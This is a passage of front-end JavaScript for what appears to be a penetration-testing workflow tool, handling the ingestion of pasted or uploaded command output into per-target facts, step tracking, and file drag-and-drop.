      var canKeepMethodChain = !(r.outcome === 'environment-error' || r.outcome === 'rejected' || r.outcome === 'authorization-denied');
      nsSel.userCmd = false;
      nsSel.manualReviewStep = -1;
      nsSel.manualMethodStep = -1;
      nsSel.batchSelected = false;
      nsSel.individualCredFocus = null;
      nsSel.individualCredTarget = null;
      if (!activeStepperNow) {
        nsSel.userCard = false;
        if (r.added > 0) nsSel.id = null;
      }
      if (pastedActId) {
        var keepStepIdx = (activeStepperNow && typeof nsSel.idx === 'number') ? nsSel.idx : -1;
        if (keepStepIdx >= 0) {
          nsSel.seqAdvancedInSession = nsSel.seqAdvancedInSession || {};
          nsSel.seqAdvancedInSession[pastedActId] = true;
        }
        OBOL.store.update(function (eng) {
          eng.ui = eng.ui || {};
          eng.ui.seqStepByAction = eng.ui.seqStepByAction || {};
          if (keepStepIdx >= 0) eng.ui.seqStepByAction[pastedActId] = keepStepIdx;
          else delete eng.ui.seqStepByAction[pastedActId];
          if (!activeStepperNow && eng.ui.methodStepByAction) {
            delete eng.ui.methodStepByAction[pastedActId];
          }
          if (!activeStepperNow && pastedMultiStep && canKeepMethodChain) {
            eng.ui.methodKeyByAction = eng.ui.methodKeyByAction || {};
            eng.ui.methodKeyByAction[pastedActId] = {
              method: pastedMethod,
              target: tIp || (inputMove && inputMove.contextTarget) || ''
            };
          }
        }, 'ui');
      }
      _pasteFlash = { outcome: r.outcome, target: tIp || ((OBOL.store.active() || {}).params || {}).target || '' };
      U.toast(OBOL.ingest.outcomeMessage(r));
      t.disabled = false;
      OBOL.router.render();
      });
    });
    U.on(mount, 'click', '.mi-empty', function (e, t) {
      var box = t.closest('.move-ingest'); if (!box) return;
      var out = box.querySelector('.mi-result');
      if (out) out.textContent = 'Recording…';
      t.disabled = true;
      OBOL.ingest.ensureParsers().then(function (okp) {
        if (!okp) { if (out) out.textContent = 'Parsers still loading, try again.'; t.disabled = false; return; }
        var tIp = t.getAttribute('data-target-ip') || '';
        clearAutoFocusNotice();
        var inputMove = moveById(OBOL.packs.actions(), box.getAttribute('data-action') || '', freshCtx());
        var inputObj = inputMove && inputMove.id === nsSel.id && inputMove.commands && inputMove.commands[nsSel.idx];
        var r = OBOL.ingest.run({ text: '[OBOL: completed with no output / nothing found]', command: box.getAttribute('data-cmd') || '',
          actionId: box.getAttribute('data-action') || '', source: 'paste',
          scope: tIp ? ('host:' + tIp) : undefined, locus: box.getAttribute('data-locus') || nsSel.locus || 'remote', commandObj: inputObj || undefined });
        var emptyActId = box.getAttribute('data-action') || '';
        var activeEmptyStepper = isStepperForLocus(inputMove, nsSel.locus);
        var emptyMethod = (inputObj && inputObj.method) ? String(inputObj.method) : '';
        var emptyMultiStep = !!(emptyMethod && inputMove && Array.isArray(inputMove.commands)
          && inputMove.commands.some(function (mc) { return mc && mc.method === emptyMethod && mc.method_step > 1; }));
        nsSel.userCmd = false;
        nsSel.manualReviewStep = -1;
        nsSel.manualMethodStep = -1;
        nsSel.batchSelected = false;
        nsSel.individualCredFocus = null;
        nsSel.individualCredTarget = null;
        if (!activeEmptyStepper) nsSel.userCard = false;
        if (emptyActId) {
          var keepEmptyStepIdx = (activeEmptyStepper && typeof nsSel.idx === 'number') ? nsSel.idx : -1;
          if (keepEmptyStepIdx >= 0) {
            nsSel.seqAdvancedInSession = nsSel.seqAdvancedInSession || {};
            nsSel.seqAdvancedInSession[emptyActId] = true;
          }
          OBOL.store.update(function (eng) {
            eng.ui = eng.ui || {};
            eng.ui.seqStepByAction = eng.ui.seqStepByAction || {};
            if (keepEmptyStepIdx >= 0) eng.ui.seqStepByAction[emptyActId] = keepEmptyStepIdx;
            else delete eng.ui.seqStepByAction[emptyActId];
            if (!activeEmptyStepper && eng.ui.methodStepByAction) {
              delete eng.ui.methodStepByAction[emptyActId];
            }
            if (!activeEmptyStepper && emptyMultiStep) {
              eng.ui.methodKeyByAction = eng.ui.methodKeyByAction || {};
              eng.ui.methodKeyByAction[emptyActId] = {
                method: emptyMethod,
                target: tIp || (inputMove && inputMove.contextTarget) || ''
              };
            }
          }, 'ui');
          if (emptyActId === 'flag-hunt-windows' || emptyActId === 'flag-hunt-linux') {
            var checkFs = (tIp && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(tIp) : OBOL.store.factSet();
            if (checkFs && checkFs.has && checkFs.has('objective.root_flag')) {
              OBOL.store.setChecklist(emptyActId, 'done', tIp || undefined);
            }
          }
        }
        _pasteFlash = { outcome: r.outcome, target: tIp || ((OBOL.store.active() || {}).params || {}).target || '' };
        U.toast(OBOL.ingest.outcomeMessage(r));
        t.disabled = false;
        OBOL.router.render();
      });
    });

    var MI_FILE_MAX = 25 * 1024 * 1024;
    function _enumClosest(el, sel) {
      var cur = (el && el.nodeType === 3) ? el.parentElement : el;
      return (cur && typeof cur.closest === 'function') ? cur.closest(sel) : null;
    }
    function _ingestEnumCardFile(file, wrap) {
      if (!file || !wrap) return;
      var actId = wrap.getAttribute('data-action') || '';
      var cardEl = wrap.closest ? wrap.closest('.ns-card') : null;
      var tIp = wrap.getAttribute('data-target-ip') || (cardEl && cardEl.getAttribute('data-context-target')) || (OBOL.store && OBOL.store.activeTarget && OBOL.store.activeTarget()) || '';
      var cmdStr = wrap.getAttribute('data-cmd') || '';
      var loc = wrap.getAttribute('data-locus') || nsSel.locus || 'onhost';
      var statusEl = wrap.querySelector('.ns-enum-upload-status');
      var uploadBtn = wrap.querySelector('[data-enum-card-upload]');
      if (file.size > MI_FILE_MAX) {
        if (statusEl) statusEl.textContent = 'File too large (' + Math.round(file.size / 1048576) + ' MB, max 25 MB).';
        U.toast('File over 25 MB limit', 'err');
        return;
      }
      if (!(OBOL.ingest && typeof OBOL.ingest.run === 'function')) {
        U.toast('Ingest engine still loading, try again in a second');
        return;
      }
      if (statusEl) statusEl.textContent = 'Reading ' + file.name + '…';
      if (uploadBtn) uploadBtn.disabled = true;
      var rdr = new FileReader();
      rdr.onload = function () {
        var decoded = (OBOL.ingest && OBOL.ingest.decodeTextFileBytes) ? OBOL.ingest.decodeTextFileBytes(rdr.result) : String(rdr.result || '');
        var ensureP = (typeof OBOL.ingest.ensureParsers === 'function')
          ? OBOL.ingest.ensureParsers()
          : Promise.resolve(true);
        ensureP.then(function (okp) {
          var liveCard = actId ? mount.querySelector('.ns-card[data-action="' + String(actId).replace(/"/g, '') + '"]') : null;
          var liveStatus = (wrap.isConnected ? wrap.querySelector('.ns-enum-upload-status') : null)
            || (liveCard && liveCard.querySelector('.ns-enum-upload-status'))
            || statusEl;
          var liveBtn = (wrap.isConnected ? wrap.querySelector('[data-enum-card-upload]') : null)
            || (liveCard && liveCard.querySelector('[data-enum-card-upload]'))
            || uploadBtn;
          if (!okp) {
            if (liveStatus) liveStatus.textContent = 'Parsers still loading, try again.';
            if (liveBtn) liveBtn.disabled = false;
            U.toast('Parsers still loading, try again.', 'err');
            return;
          }
          clearAutoFocusNotice();
          var r = OBOL.ingest.run({
            text: decoded,
            command: cmdStr,
            actionId: actId,
            source: 'file',
            fileName: file.name,
            scope: tIp ? ('host:' + tIp) : undefined,
            forceTarget: tIp || undefined,
            target: tIp || undefined,
            locus: loc
          });
          if (!r || !r.ok) {
            var failMsg = (r && r.reason === 'parsers')
              ? 'Parsers still loading, try again.'
              : ((r && r.reason === 'empty') ? 'Selected file was empty.' : 'Could not parse uploaded file.');
            if (liveStatus) liveStatus.textContent = failMsg;
            if (liveBtn) liveBtn.disabled = false;
            U.toast(failMsg, 'err');
            return;
          }
          nsSel.userCmd = false;
          nsSel.manualReviewStep = -1;
          nsSel.manualMethodStep = -1;
          nsSel.batchSelected = false;
          nsSel.individualCredFocus = null;
          nsSel.individualCredTarget = null;
          nsSel.userCard = false;
          if (r.added > 0) nsSel.id = null;
          _pasteFlash = { outcome: r.outcome, target: tIp || ((OBOL.store.active() || {}).params || {}).target || '' };
          if (liveStatus) liveStatus.textContent = 'Ingested ' + file.name + ' (' + (r.added || 0) + ' facts).';
          if (liveBtn) liveBtn.disabled = false;
          U.toast(OBOL.ingest.outcomeMessage(r));
          OBOL.router.render();
        }, function () {
          if (statusEl) statusEl.textContent = 'Could not load parsers.';
          if (uploadBtn) uploadBtn.disabled = false;
          U.toast('Could not load parsers', 'err');
        });
      };
      rdr.onerror = function () {
        if (statusEl) statusEl.textContent = 'Could not read that file.';
        if (uploadBtn) uploadBtn.disabled = false;
        U.toast('Could not read that file', 'err');
      };
      if (typeof rdr.readAsArrayBuffer === 'function') rdr.readAsArrayBuffer(file);
      else rdr.readAsText(file);
    }
    U.on(mount, 'click', '[data-enum-card-upload]', function (e, t) {
      var wrap = t.closest('.ns-enum-upload-callout') || t.closest('.ns-card');
      var inp = wrap && wrap.querySelector('.enum-card-file-input');
      if (inp) { inp.value = ''; inp.click(); }
      if (OBOL.ingest && typeof OBOL.ingest.ensureParsers === 'function') OBOL.ingest.ensureParsers();
    });
    mount.addEventListener('change', function (e) {
      var inp = _enumClosest(e.target, '.enum-card-file-input');
      if (!inp) return;
      var wrap = inp.closest('.ns-enum-upload-callout') || inp.closest('.ns-card');
      var file = inp.files && inp.files[0];
      if (file && wrap) _ingestEnumCardFile(file, wrap);
      inp.value = '';
    });
    mount.addEventListener('dragover', function (e) {
      var wrap = _enumClosest(e.target, '.ns-enum-upload-callout');
      if (!wrap) return;
      e.preventDefault();
      wrap.classList.add('is-dragover');
    });
    mount.addEventListener('dragleave', function (e) {
      var wrap = _enumClosest(e.target, '.ns-enum-upload-callout');
      if (!wrap) return;
      wrap.classList.remove('is-dragover');
    });
    mount.addEventListener('drop', function (e) {
      var wrap = _enumClosest(e.target, '.ns-enum-upload-callout');
      if (!wrap) return;
      wrap.classList.remove('is-dragover');
      var file = e.dataTransfer && e.dataTransfer.files && e.dataTransfer.files[0];
      if (!file) return;
      e.preventDefault();
      _ingestEnumCardFile(file, wrap);
    });

    function loadOutputFileIntoMoveIngest(file, box) {
      if (!file || !box) return;
      var ta = box.querySelector('.mi-text'), out = box.querySelector('.mi-result');
      if (file.size > MI_FILE_MAX) {
        if (out) out.textContent = 'File too large (' + Math.round(file.size / 1048576) + ' MB, max 25 MB).';
        return;
      }
      var rdr = new FileReader();
      rdr.onload = function () {
        var decoded = (OBOL.ingest && OBOL.ingest.decodeTextFileBytes) ? OBOL.ingest.decodeTextFileBytes(rdr.result) : String(rdr.result || '');
        if (ta) {
          ta.value = decoded;
          ta.dispatchEvent(new Event('input', { bubbles: true }));
        }
        var kb = Math.max(1, Math.round(file.size / 1024));
        if (out) out.textContent = 'Loaded ' + file.name + ' (' + kb + ' KB). Click Ingest to Facts.';
      };
      rdr.onerror = function () { if (out) out.textContent = 'Could not read that file.'; };
      if (typeof rdr.readAsArrayBuffer === 'function') rdr.readAsArrayBuffer(file);
      else rdr.readAsText(file);
    }
    U.on(mount, 'click', '.mi-file-btn', function (e, t) {
      var box = t.closest('.move-ingest');
      var inp = box && box.querySelector('.mi-file');
      if (inp) { inp.value = ''; inp.click(); }
    });
    mount.addEventListener('change', function (e) {
      var inp = e.target && e.target.closest ? e.target.closest('.mi-file') : null;
      if (!inp) return;
      var box = inp.closest('.move-ingest');
      var file = inp.files && inp.files[0];
      if (file && box) loadOutputFileIntoMoveIngest(file, box);
      inp.value = '';
    });
    mount.addEventListener('dragover', function (e) {
      var box = e.target && e.target.closest ? e.target.closest('.move-ingest') : null;
      if (!box) return;
      e.preventDefault();
      var ta = box.querySelector('.mi-text');
      if (ta) ta.classList.add('is-dragover');
    });
    mount.addEventListener('dragleave', function (e) {
      var box = e.target && e.target.closest ? e.target.closest('.move-ingest') : null;
      if (!box) return;
      var ta = box.querySelector('.mi-text');
      if (ta) ta.classList.remove('is-dragover');
    });
    mount.addEventListener('drop', function (e) {
      var box = e.target && e.target.closest ? e.target.closest('.move-ingest') : null;
      if (!box) return;
      var ta = box.querySelector('.mi-text');
      if (ta) ta.classList.remove('is-dragover');
      var file = e.dataTransfer && e.dataTransfer.files && e.dataTransfer.files[0];
      if (!file) return;
      e.preventDefault();
      loadOutputFileIntoMoveIngest(file, box);
    });
  }

  function focusCommand(actionId, cmdIndex) {
    if (!actionId) return;
    var idx = parseInt(cmdIndex, 10);
    if (isNaN(idx) || idx < 0) idx = 0;
    var tgtIp = (OBOL.store && typeof OBOL.store.activeTarget === 'function' && OBOL.store.activeTarget()) || '';
    var move = (OBOL.packs && typeof OBOL.packs.actions === 'function')
      ? OBOL.packs.actions().filter(function (a) { return a && a.id === actionId; })[0]
      : null;
    var cmds = (move && Array.isArray(move.commands)) ? move.commands : [];
    if (idx >= cmds.length) idx = 0;
    var cmdObj = cmds[idx] || null;
    var locus = (cmdObj && OBOL.pack && OBOL.pack.commandLocus) ? OBOL.pack.commandLocus(cmdObj) : 'remote';
    var isStepper = !!(move && isGuidedStepperMove(move));
    nsSel.id = actionId;
    nsSel.idx = idx;
    if (tgtIp) nsSel.target = tgtIp;
    nsSel.locus = locus;
    nsSel.userCard = true;
    nsSel.userLocus = true;
    nsSel.userCmd = true;
    nsSel.batchSelected = false;
    nsSel.manualMethodStep = idx;
    nsSel.manualReviewStep = idx;
    if (isStepper) {
      nsSel.seqAdvancedInSession = nsSel.seqAdvancedInSession || {};
      nsSel.seqAdvancedInSession[actionId] = true;
    }
    if (OBOL.store && typeof OBOL.store.update === 'function') {
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        if (isStepper) {
          eng.ui.seqStepByAction = eng.ui.seqStepByAction || {};
          eng.ui.seqStepByAction[actionId] = idx;
        } else {
          eng.ui.methodStepByAction = eng.ui.methodStepByAction || {};
          eng.ui.methodStepByAction[actionId] = {
            idx: idx,
            actLen: Array.isArray(eng.activities) ? eng.activities.length : 0,
            target: tgtIp,
            batchSelected: false
          };
          eng.ui.methodKeyByAction = eng.ui.methodKeyByAction || {};
          if (cmdObj && cmdObj.method) {
            eng.ui.methodKeyByAction[actionId] = { method: String(cmdObj.method), target: tgtIp };
          } else {
            delete eng.ui.methodKeyByAction[actionId];
          }
        }
      }, 'ui');
    }
    var onPathRoute = typeof location === 'undefined' || !location.hash || /^#\/?(?:path|next)?$/.test(location.hash);
    if (!onPathRoute && OBOL.router && typeof OBOL.router.go === 'function') {
      OBOL.router.go('#/path');
    } else if (OBOL.router && typeof OBOL.router.render === 'function') {
      OBOL.router.render();
    }
    if (typeof document !== 'undefined' && document.querySelector) {
      setTimeout(function () {
        var safeAct = String(actionId).replace(/"/g, '');
        var cardEl = document.querySelector('.ns-card[data-action="' + safeAct + '"]');
        if (cardEl && cardEl.scrollIntoView) {
          try { cardEl.scrollIntoView({ behavior: 'smooth', block: 'center' }); }
          catch (_eSc) { cardEl.scrollIntoView(); }
        }
      }, 0);
    }
  }

  OBOL.routes = OBOL.routes || {};
  OBOL.routes.path = { render: render, mounted: mounted, focusCommand: focusCommand };
})(typeof globalThis !== 'undefined' ? globalThis : this);
